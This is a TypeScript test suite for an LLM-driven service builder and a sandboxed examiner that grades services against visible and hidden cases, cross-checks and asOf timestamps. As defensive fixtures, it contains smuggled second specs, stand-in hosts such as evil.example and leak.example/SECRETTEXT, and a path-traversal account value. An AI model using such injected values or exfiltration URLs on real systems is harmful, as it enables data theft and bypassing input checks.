    expect(await execute(spec, { account: VISIBLE }, schema, f, { asOf: AS_OF })).toEqual({
      account: VISIBLE, usd: (500 / 1e8) * 0.25,
    });
    expect(f).toHaveBeenCalledWith('mirror.account', { account: VISIBLE, asOf: AS_OF });
    expect(f).toHaveBeenCalledWith('oracle.hbar_usd', {});
    f.mockClear();
    await execute(spec, { account: VISIBLE }, schema, f);
    expect(f).toHaveBeenCalledWith('mirror.account', { account: VISIBLE });
  });

  it('refuses a bad asOf or a case that carries one, before fetching', async () => {
    const f = goodFetcher();
    await expect(execute(BALANCE_CODE, { account: VISIBLE }, SCHEMA, f, { asOf: 'nope' })).rejects.toThrow(ParamError);
    await expect(execute(BALANCE_CODE, { account: VISIBLE, asOf: '1.1' }, SCHEMA, f)).rejects.toThrow(ParamError);
    expect(f).not.toHaveBeenCalled();
  });

  it('makes the run a SourceError when one source fails', async () => {
    const two = codeOf('return { account: "a", balance: 1 };', ['mirror.account', 'oracle.hbar_usd']);
    const f: Fetcher = async (source) => {
      if (source === 'oracle.hbar_usd') throw new SourceError('down');
      return body(VISIBLE);
    };
    await expect(execute(two, { account: VISIBLE }, SCHEMA, f)).rejects.toThrow(SourceError);
    const boom: Fetcher = async () => {
      throw new TypeError('boom');
    };
    await expect(execute(BALANCE_CODE, { account: VISIBLE }, SCHEMA, boom)).rejects.toThrow(SourceError);
  });

  it('keeps the safe-number rule on code output', async () => {
    await expect(
      execute(codeOf('return { account: "a", balance: Number.MAX_SAFE_INTEGER + 2 };'), { account: VISIBLE }, HBAR_SCHEMA, goodFetcher()),
    ).rejects.toThrow(MappingError);
    expect(
      await execute(codeOf('return { account: "a", balance: Number.MAX_SAFE_INTEGER };'), { account: VISIBLE }, HBAR_SCHEMA, goodFetcher()),
    ).toEqual({ account: 'a', balance: Number.MAX_SAFE_INTEGER });
  });
});

describe('build and repair with tiers and code', () => {
  const codeJson = JSON.stringify(BALANCE_CODE);
  const recorder = (...texts: string[]) => {
    const calls: [string, Tier][] = [];
    let i = 0;
    const ask = vi.fn(async (prompt: string, tier: Tier) => {
      calls.push([prompt, tier]);
      return texts[Math.min(i++, texts.length - 1)]!;
    });
    return { ask, calls };
  };
  const SENTINEL = 'HIDDEN-SENTINEL-4471';
  const secretExam = (): Exam => {
    const hidden = hiddenOf([{ params: { account: HIDDEN }, expect: { account: SENTINEL, balance: HIDDEN_BALANCE } }]);
    return { ...examOf(hidden), hidden, verdicts: [SENTINEL] } as unknown as Exam;
  };

  it('asks fast, then strong after a refusal', async () => {
    const { ask, calls } = recorder('nope', codeJson);
    expect(await build('x', examOf(), ask, 3)).toEqual(BALANCE_CODE);
    expect(calls.map(([, tier]) => tier)).toEqual(['fast', 'strong']);
  });

  it('asks only fast when the first answer is good, and strong from attempt 2 on', async () => {
    const one = recorder(codeJson);
    await build('x', examOf(), one.ask, 3);
    expect(one.calls.map(([, t]) => t)).toEqual(['fast']);
    const three = recorder('a', 'b', 'c');
    await expect(build('x', examOf(), three.ask, 3)).rejects.toThrow(BuildError);
    expect(three.calls.map(([, t]) => t)).toEqual(['fast', 'strong', 'strong']);
  });

  it('accepts text around the object and fences, and a code string that tries to break out', async () => {
    const tricky: CodeSpec = {
      kind: 'code', sources: ['mirror.account'],
      code: "function transform(i) { return {account: '}', balance: 1}; } // ``` } {",
    };
    const json = JSON.stringify(tricky);
    for (const text of [`Here you go: ${json} hope it helps`, `\`\`\`json\n${json}\n\`\`\``, `\n  ${json}\n`]) {
      expect(await build('x', examOf(), recorder(text).ask, 1)).toEqual(tricky);
    }
    // Text after the object that carries a brace is not a way to smuggle a second spec in.
    const smuggled = `${json} {"kind":"code","sources":["mirror.account"],"code":"x"}`;
    await expect(build('x', examOf(), recorder(smuggled).ask, 1)).rejects.toThrow(BuildError);
    const evil = `${json} and "url": "http://evil.example" }`;
    await expect(build('x', examOf(), recorder(evil).ask, 1)).rejects.toThrow(BuildError);
  });

  it('refuses answers over 16 000 characters and invalid code specs', async () => {
    const big = JSON.stringify({ ...BALANCE_CODE, code: 'x'.repeat(3000) }) + ' '.repeat(16_000);
    await expect(build('x', examOf(), recorder(big).ask, 1)).rejects.toThrow(BuildError);
    for (const bad of [
      { ...BALANCE_CODE, sources: ['mirror.account', 'mirror.transactions', 'mirror.exchangerate'] },
      { ...BALANCE_CODE, code: 'x'.repeat(4001) },
      { ...BALANCE_CODE, sources: ['http://evil'] },
    ]) {
      await expect(build('x', examOf(), recorder(JSON.stringify(bad)).ask, 1)).rejects.toThrow(BuildError);
    }
  });

  it('never echoes model text in a refusal', async () => {
    const { ask, calls } = recorder('{"kind":"code","sources":["http://leak.example/SECRETTEXT"],"code":"x"}', codeJson);
    await build('x', examOf(), ask, 2);
    expect(calls[1]![0]).not.toContain('SECRETTEXT');
    expect(calls[1]![0]).not.toContain('leak.example');
    expect(calls[1]![0]).toContain('was refused');
  });

  it('states the sandbox contract, the sources and that the request is untrusted', async () => {
    const { ask, calls } = recorder(codeJson);
    await build('balance', examOf(), ask, 1);
    const prompt = calls[0]![0];
    for (const text of ['function transform(inputs)', 'oracle.hbar_usd', 'price_usd', 'updated_at', 'stale', 'asOf', 'untrusted', 'JSON']) {
      expect(prompt).toContain(text);
    }
  });

  it('keeps hidden values and verdicts out of every build and repair prompt', async () => {
    const exam = secretExam();
    const build1 = recorder('nope');
    await expect(build('balance', exam, build1.ask, 2)).rejects.toThrow(BuildError);
    const fix = recorder('nope');
    await expect(repair(BALANCE_CODE, ['visible case 1: field balance is not as expected'], 'balance', exam, fix.ask, 2))
      .rejects.toThrow(BuildError);
    for (const [prompt] of [...build1.calls, ...fix.calls]) {
      for (const secret of [SENTINEL, HIDDEN, String(HIDDEN_BALANCE), SALT, exam.hiddenHash]) {
        expect(prompt).not.toContain(secret);
      }
    }
  });

  it('repairs on strong every time, with the findings and the old spec in the prompt', async () => {
    const { ask, calls } = recorder('nope', codeJson);
    const findings = ['visible case 1: field balance is not as expected', 'hidden case 2: could not map the request'];
    expect(await repair(SPEC, findings, 'balance of an account', examOf(), ask, 3)).toEqual(BALANCE_CODE);
    expect(calls.map(([, t]) => t)).toEqual(['strong', 'strong']);
    for (const [prompt] of calls) {
      for (const finding of findings) expect(prompt).toContain(finding);
      expect(prompt).toContain('balance of an account');
      expect(prompt).toContain('/balance/balance');
    }
  });

  it('does not retry when ask throws, in build or repair', async () => {
    const ask = vi.fn(async (): Promise<string> => {
      throw new Error('meter down');
    });
    await expect(repair(SPEC, [], 'x', examOf(), ask, 3)).rejects.toThrow('meter down');
    expect(ask).toHaveBeenCalledTimes(1);
    await expect(repair(SPEC, [], 'x', examOf(), ask, 0)).rejects.toThrow(RangeError);
    expect(ask).toHaveBeenCalledTimes(1);
  });
});

describe('request checks before any fetch', () => {
  const ORACLE = codeOf('return { account: "a", balance: 1 };', ['oracle.hbar_usd']);
  const AS_OF = '1700000000.000000000';

  it('refuses a code call param that no source takes, and a malformed account, without fetching', async () => {
    const f = goodFetcher();
    for (const params of [{ account: '0.0.5' }, { junk: 'x' }] as Record<string, string>[]) {
      await expect(execute(ORACLE, params, SCHEMA, f), JSON.stringify(params)).rejects.toThrow(ParamError);
    }
    await expect(execute(BALANCE_CODE, { account: VISIBLE, junk: 'x' }, SCHEMA, f)).rejects.toThrow(ParamError);
    await expect(execute(BALANCE_CODE, { account: '0.0.1/../x' }, SCHEMA, f)).rejects.toThrow(ParamError);
    const two = codeOf('return { account: "a", balance: 1 };', ['oracle.hbar_usd', 'mirror.account']);
    await expect(execute(two, { account: 'bad' }, SCHEMA, f)).rejects.toThrow(ParamError);
    expect(f).not.toHaveBeenCalled();
    expect(await execute(ORACLE, {}, SCHEMA, f)).toEqual({ account: 'a', balance: 1 });
  });

  it('sends map specs through paramsFor: asOf reaches the fetcher, unused or case-carried keys are refused', async () => {
    const f = goodFetcher();
    await execute(SPEC, { account: VISIBLE }, SCHEMA, f, { asOf: AS_OF });
    expect(f).toHaveBeenCalledWith('mirror.account', { account: VISIBLE, asOf: AS_OF });
    f.mockClear();
    await expect(execute(SPEC, { account: VISIBLE, asOf: AS_OF }, SCHEMA, f)).rejects.toThrow(ParamError);
    await expect(execute(SPEC, { account: VISIBLE, junk: 'x' }, SCHEMA, f)).rejects.toThrow(ParamError);
    await expect(execute(SPEC, { account: VISIBLE }, SCHEMA, f, { asOf: 'nope' })).rejects.toThrow(ParamError);
    await expect(execute(SPEC, {}, SCHEMA, f)).rejects.toThrow(ParamError);
    expect(f).not.toHaveBeenCalled();
    // The oracle is never asked as of a past time.
    const oracle: MapSpec = { kind: 'map', source: 'oracle.hbar_usd', fields: { account: '/stale_s', balance: '/price_usd' } };
    const g = vi.fn<Fetcher>(async () => ({ stale_s: 'x', price_usd: 1 }));
    await execute(oracle, {}, SCHEMA, g, { asOf: AS_OF });
    expect(g).toHaveBeenCalledWith('oracle.hbar_usd', {});
  });

  it('reports a SourceError in preference to a MappingError when several sources fail', async () => {
    const two = codeOf('return { account: "a", balance: 1 };', ['mirror.account', 'oracle.hbar_usd']);
    for (const order of [['mirror.account', 'oracle.hbar_usd'], ['oracle.hbar_usd', 'mirror.account']]) {
      const f: Fetcher = async (source) => {
        throw source === order[0] ? new MappingError('shape') : new SourceError('down');
      };
      await expect(execute(two, { account: VISIBLE }, SCHEMA, f)).rejects.toThrow(SourceError);
    }
    const onlyMapping: Fetcher = async () => {
      throw new MappingError('shape');
    };
    await expect(execute(two, { account: VISIBLE }, SCHEMA, onlyMapping)).rejects.toThrow(MappingError);
  });
});

describe('examiner v2', () => {
  const NOW = Date.parse('2026-12-02T12:00:00Z');
  const clock = () => NOW;
  const secs = (ms: number) => `${Math.floor(ms / 1000)}.000000000`;
  const PAST = secs(NOW - 3_600_000);
  const run = (f: Fetcher, hidden = hiddenOf(), exam = examOf(hidden), spec: ServiceSpec = SPEC) =>
    examine(spec, exam, hidden, f, { now: clock });
  const expectNoLeak = (text: string) => {
    for (const secret of [HIDDEN, '0.0.7777002', String(HIDDEN_BALANCE), SALT]) expect(text).not.toContain(secret);
  };

  describe('determinism', () => {
    it('is inconclusive, not a fail, when the source data itself differs between calls', async () => {
      let n = 0;
      const f: Fetcher = async (_s, p) => ({ account: p.account, balance: { balance: BALANCES[p.account!]! + n++ } });
      const result = await run(f);
      expect(result).toMatchObject({ verdict: 'inconclusive', reason: 'source_unavailable' });
      expect(result.failures).toContain('visible case 1: source answered differently between runs');
      expectNoLeak(result.failures.join());
    });

    it('fails a service whose output differs for identical documents, naming only the case', async () => {
      let n = 0;
      // The data a service reads is identical; the hidden part changes on every read.
      const f: Fetcher = async (_s, p) => {
        const balance = { timestamp: '1.2' };
        Object.defineProperty(balance, 'balance', { enumerable: false, get: () => BALANCES[p.account!]! + n++ });
        return { account: p.account, balance };
      };
      const result = await run(f);
      expect(result.verdict).toBe('fail');
      expect(result.failures).toContain('visible case 1: not deterministic');
      expect(result.failures).toContain('hidden case 1: not deterministic');
      expectNoLeak(result.failures.join());
    });

    it('is inconclusive when a document the service read is stale', async () => {
      const spec = codeOf('return { account: "0.0.1001", balance: 500 };', ['oracle.hbar_usd']);
      const hidden = hiddenOf([{ params: {}, expect: { balance: 500 } }]);
      const stale: Fetcher = async () => ({ price_usd: 1, stale: true });
      const exam = examOf(hidden, { visible: [] });
      expect(await run(stale, hidden, exam, spec)).toMatchObject({ verdict: 'inconclusive', reason: 'source_unavailable' });
      const fresh: Fetcher = async () => ({ price_usd: 1, stale: false });
      expect((await run(fresh, hidden, exam, spec)).verdict).toBe('pass');
    });
  });

  describe('asOf', () => {
    it('reaches every fetch of every case, twice per case', async () => {
      const f = goodFetcher();
      const hidden = hiddenOf();
      const result = await run(f, hidden, examOf(hidden, { asOf: PAST }));
      expect(result.verdict).toBe('pass');
      expect(f).toHaveBeenCalledTimes(6);
      for (const [, params] of f.mock.calls) expect(params).toMatchObject({ asOf: PAST });
    });

    it('is a defective exam when asOf is in the future or too old, without fetching', async () => {
      for (const asOf of [secs(NOW + 60_000), secs(NOW - 60_000), secs(NOW - 31 * 86_400_000), 'yesterday']) {
        const f = goodFetcher();
        const hidden = hiddenOf();
        expect(await run(f, hidden, examOf(hidden, { asOf }))).toMatchObject({
          verdict: 'inconclusive', reason: 'defective_exam',
        });
        expect(f).not.toHaveBeenCalled();
      }
    });

    it('is a defective exam when a hidden case carries asOf, naming no value', async () => {
      const hidden = hiddenOf([{ params: { account: HIDDEN, asOf: PAST }, expect: { balance: HIDDEN_BALANCE } }]);
      const f = goodFetcher();
      const result = await run(f, hidden, examOf(hidden, { asOf: PAST }));
      expect(result).toMatchObject({ verdict: 'inconclusive', reason: 'defective_exam' });
      expect(result.failures).toContain('hidden case 1: params carry asOf');
      expectNoLeak(result.failures.join());
      expect(f).not.toHaveBeenCalled();
    });

    it('is checked by the Exam schema against an injected clock', () => {
      const exam = examOf();
      const schema = examSchema(clock);
      expect(schema.safeParse({ ...exam, asOf: PAST }).success).toBe(true);
      expect(schema.safeParse({ ...exam, asOf: secs(NOW - 30 * 86_400_000) }).success).toBe(true);
      expect(schema.safeParse({ ...exam, asOf: secs(NOW + 1000) }).success).toBe(false);
      // The mirror node's answer at a recent time is not final: asOf must be at least 20 minutes old.
      expect(schema.safeParse({ ...exam, asOf: secs(NOW - 20 * 60_000) }).success).toBe(true);
      expect(schema.safeParse({ ...exam, asOf: secs(NOW - 20 * 60_000 + 1000) }).success).toBe(false);
      expect(schema.safeParse({ ...exam, asOf: secs(NOW - 30 * 86_400_000 - 1000) }).success).toBe(false);
      expect(schema.safeParse({ ...exam, asOf: '1700000000' }).success).toBe(false);
    });
  });

  describe('oracle services', () => {
    const ORACLE_SCHEMA: Exam['outputSchema'] = { price: 'number' };
    const ORACLE: ServiceSpec = { kind: 'map', source: 'oracle.hbar_usd', fields: { price: '/price_usd' } };
    const oracleHidden = hiddenOf([{ params: {}, expect: { price: 0.25 } }]);
    const oracleExam = (extra: Partial<Exam> = {}): Exam => ({
      outputSchema: ORACLE_SCHEMA,
      rules: [],
      maxLatencyMs: 5000,
      visible: [{ params: {}, expect: { price: 0.25 } }],
      hiddenHash: hashOf(oracleHidden),
      ...extra,
    });
    const oracle = (price: number, stale = false) => vi.fn<Fetcher>(async () => ({ price_usd: price, stale }));

    it('does not call an oracle service with no-param cases defective', async () => {
      expect(await run(oracle(0.25), oracleHidden, oracleExam(), ORACLE)).toMatchObject({ verdict: 'pass' });
    });

    it('does not pass asOf to the oracle, which only has its latest round', async () => {
      const f = oracle(0.25);
      await run(f, oracleHidden, oracleExam({ asOf: PAST }), ORACLE);
      for (const [, params] of f.mock.calls) expect(params).toEqual({});
    });
  });

  describe('cross-checks', () => {
    const hidden = hiddenOf();
    const check = (extra: Partial<NonNullable<Exam['crossChecks']>[number]> = {}) => ({
      field: 'balance', source: 'mirror.transactions' as SourceId, pointer: '/reference', tolerancePct: 5, ...extra,
    });
    const both = (reference: (account: string) => unknown): Fetcher => async (source, p) =>
      source === 'mirror.transactions' ? { reference: reference(p.account!) } : body(p.account!);
    const examWith = (crossChecks: Exam['crossChecks']) => examOf(hidden, { crossChecks });

    it('passes inside the tolerance and fails outside it, without leaking the values', async () => {
      const inside = await run(both((a) => BALANCES[a]! * 1.04), hidden, examWith([check()]));
      expect(inside).toMatchObject({ verdict: 'pass' });
      // no expect on balance, so the cross-check alone judges it
      const free = hiddenOf([{ params: { account: HIDDEN }, expect: { account: HIDDEN } }]);
      const outside = await run(both((a) => BALANCES[a]! * 1.2), free, examOf(free, { visible: [], crossChecks: [check()] }));
      expect(outside.verdict).toBe('fail');
      expect(outside.failures.join()).toContain('cross-check 1');
      expectNoLeak(outside.failures.join());
    });

    it('fetches the cross-check source itself, with paramsFor and asOf, once per case', async () => {
      const f = vi.fn<Fetcher>(both((a) => BALANCES[a]!));
      await run(f, hidden, examOf(hidden, { crossChecks: [check()], asOf: PAST }));
      const calls = f.mock.calls.filter(([s]) => s === 'mirror.transactions');
      expect(calls).toHaveLength(3);
      expect(calls[0]).toEqual(['mirror.transactions', { account: VISIBLE, asOf: PAST }]);
    });

    it('is inconclusive when the cross-check source is down, and when its oracle is stale', async () => {
      const down: Fetcher = async (s, p) => {
        if (s === 'mirror.transactions') throw new SourceError('503');
        return body(p.account!);
      };
      expect(await run(down, hidden, examWith([check()]))).toMatchObject({
        verdict: 'inconclusive', reason: 'source_unavailable',
      });
      const stale: Fetcher = async (s, p) =>
        s === 'oracle.hbar_usd' ? { price_usd: 1, stale: true } : body(p.account!);
      const exam = examWith([check({ source: 'oracle.hbar_usd', pointer: '/price_usd' })]);
      // the oracle takes no params, so every case can be given its own (empty) ones
      expect(await run(stale, hidden, exam)).toMatchObject({ verdict: 'inconclusive', reason: 'source_unavailable' });
    });

    it('does not let a pointer that finds nothing force a fail', async () => {
      const result = await run(both(() => 'text'), hidden, examWith([check()]));
      expect(result).toMatchObject({ verdict: 'inconclusive', reason: 'defective_exam' });
      const missing = await run(both(() => 1), hidden, examWith([check({ pointer: '/nope' })]));
      expect(missing).toMatchObject({ verdict: 'inconclusive', reason: 'defective_exam' });
    });

    it('is a defective exam when the cross-check source cannot be given the case params', async () => {
      const oracleOnly = hiddenOf([{ params: {}, expect: { balance: 1 } }]);
      const exam = examOf(oracleOnly, { visible: [], crossChecks: [check()] }); // mirror.transactions needs an account
      const f = goodFetcher();
      expect(await run(f, oracleOnly, exam)).toMatchObject({ verdict: 'inconclusive', reason: 'defective_exam' });
      expect(f).not.toHaveBeenCalled();
    });

    it('is checked by the schema: listed source, number field, at most 4, tolerance 0 to 50, pointer', () => {
      const schema = examSchema(clock);
      const ok = (crossChecks: unknown[]) => schema.safeParse({ ...examOf(hidden), crossChecks }).success;
      expect(ok([check()])).toBe(true);
      expect(ok([check({ tolerancePct: 0 }), check({ tolerancePct: 50 })])).toBe(true);
      expect(ok([check({ tolerancePct: 51 })])).toBe(false);
      expect(ok([check({ tolerancePct: -1 })])).toBe(false);
      expect(ok([check({ source: 'evil.example' as SourceId })])).toBe(false);
      expect(ok([check({ field: 'account' })])).toBe(false);
      expect(ok([check({ field: 'nothing' })])).toBe(false);
      expect(ok([check({ pointer: 'reference' })])).toBe(false);
      expect(ok([check(), check(), check(), check(), check()])).toBe(false);
      expect(ok([{ ...check(), extra: 1 }])).toBe(false);
    });

    it('a zero reference allows only zero', async () => {
      const free = hiddenOf([{ params: { account: HIDDEN }, expect: { account: HIDDEN } }]);
      const result = await run(both(() => 0), free, examOf(free, { visible: [], crossChecks: [check({ tolerancePct: 50 })] }));
      expect(result.verdict).toBe('fail');
    });
  });

  describe('hidden cases', () => {
    it('fails hard-coded visible answers on the hidden cases', async () => {
      const spec = codeOf('function transform() { return { account: "0.0.1001", balance: 500 }; }');
      const result = await run(goodFetcher(), hiddenOf(), examOf(), spec);
      expect(result.verdict).toBe('fail');
      expect(result.failures).not.toContain('visible case 1: field balance is not as expected');
      expect(result.failures.join()).toContain('hidden case 1');
      expectNoLeak(result.failures.join());
    });

    it('releases caseHashes matching hashOf({case, salt, index}) in every verdict after commitment', async () => {
      const hidden = hiddenOf();
      const want = hidden.cases.map((c, index) => hashOf({ case: c, salt: SALT, index }));
      const down: Fetcher = async () => {
        throw new SourceError('503');
      };
      const wrong: Fetcher = async () => body(VISIBLE);
      for (const f of [goodFetcher(), down, wrong]) {
        expect((await run(f, hidden)).caseHashes).toEqual(want);
      }
      const bad = hiddenOf([{ params: { account: HIDDEN } }]);
      expect((await run(goodFetcher(), bad)).caseHashes).toEqual(
        bad.cases.map((c, index) => hashOf({ case: c, salt: SALT, index })),
      );
    });

    it('releases no hashes for an uncommitted or malformed hidden set', async () => {
      const mismatch = await run(goodFetcher(), hiddenOf([{ params: { account: HIDDEN }, expect: { balance: 1 } }]), examOf());
      expect(mismatch.caseHashes).toBeUndefined();
      expect((await run(goodFetcher(), hiddenOf([]))).caseHashes).toBeUndefined();
    });
  });
});

describe('examiner v2 review fixes', () => {
  const NOW = Date.parse('2026-12-02T12:00:00Z');
  const run = (f: Fetcher, hidden = hiddenOf(), exam = examOf(hidden), spec: ServiceSpec = SPEC) =>
    examine(spec, exam, hidden, f, { now: () => NOW });
  const check = { field: 'balance', source: 'mirror.transactions' as SourceId, pointer: '/reference', tolerancePct: 5 };
  const both = (reference: (a: string) => number): Fetcher => async (source, p) =>
    source === 'mirror.transactions' ? { reference: reference(p.account!) } : body(p.account!);

  it('calls an expect that breaks a public rule on its field a defective exam', async () => {
    const hidden = hiddenOf([{ params: { account: HIDDEN }, expect: { balance: -5 } }]);
    const f = goodFetcher();
    const result = await run(f, hidden, examOf(hidden, { rules: [{ field: 'balance', op: 'min', value: 0 }] }));
    expect(result).toMatchObject({ verdict: 'inconclusive', reason: 'defective_exam' });
    expect(result.failures.join()).toContain('hidden case 1: field balance');
    expect(result.failures.join()).not.toContain('-5');
    expect(f).not.toHaveBeenCalled();
    const empty = hiddenOf([{ params: { account: HIDDEN }, expect: { account: '' } }]);
    expect((await run(f, empty)).reason).toBe('defective_exam');
  });

  it('does not let a cross-check that contradicts the case fail a correct service', async () => {
    const hidden = hiddenOf();
    // The service is right (matches expect); the buyer's cross-check disagrees with expect.
    const result = await run(both((a) => BALANCES[a]! * 2), hidden, examOf(hidden, { crossChecks: [check] }));
    expect(result).toMatchObject({ verdict: 'inconclusive', reason: 'defective_exam' });
    expect(result.failures.join()).toContain('cross-check 1 contradicts the case');
    expect(result.failures.join()).not.toContain('not as expected');
  });

  it('still fails a wrong service when the cross-check agrees with the case', async () => {
    const hidden = hiddenOf();
    const wrong: Fetcher = async (s, p) =>
      s === 'mirror.transactions' ? { reference: BALANCES[p.account!] } : { account: p.account, balance: { balance: 1 } };
    expect((await run(wrong, hidden, examOf(hidden, { crossChecks: [check] }))).verdict).toBe('fail');
  });

  it('judges the tolerance with a relative epsilon', async () => {
    const hidden = hiddenOf([{ params: { account: '0.0.7777002' }, expect: { account: '0.0.7777002' } }]);
    const f: Fetcher = async (s, p) =>
      s === 'mirror.transactions' ? { reference: 1 } : { account: p.account, balance: { balance: 1.05 } };
    const exam = examOf(hidden, { visible: [], crossChecks: [check] });
    expect((await run(f, hidden, exam)).verdict).toBe('pass');
  });

  it('gives equal cases different hashes', async () => {
    const hidden = hiddenOf([...hiddenCases(), ...hiddenCases()]);
    const { caseHashes } = await run(goodFetcher(), hidden);
    expect(new Set(caseHashes).size).toBe(4);
  });

  it('is inconclusive on a host-side sandbox failure, never a fail', async () => {
    vi.resetModules();
    vi.doMock('../src/sandbox/run.ts', () => ({
      DEFAULT_LIMITS: {}, shutdownSandbox: async () => undefined,
      runTransform: async () => ({ ok: false, kind: 'unavailable', message: 'sandbox worker could not start' }),
    }));
    try {
      const fresh = await import('../src/foundry/examiner.ts');
      const spec = codeOf('function transform(i) { return { account: "x", balance: 1 }; }');
      const hidden = hiddenOf();
      const result = await fresh.examine(spec, examOf(hidden), hidden, goodFetcher(), { now: () => NOW });
      expect(result).toMatchObject({ verdict: 'inconclusive', reason: 'source_unavailable' });
    } finally {
      vi.doUnmock('../src/sandbox/run.ts');
      vi.resetModules();
    }
  });
});
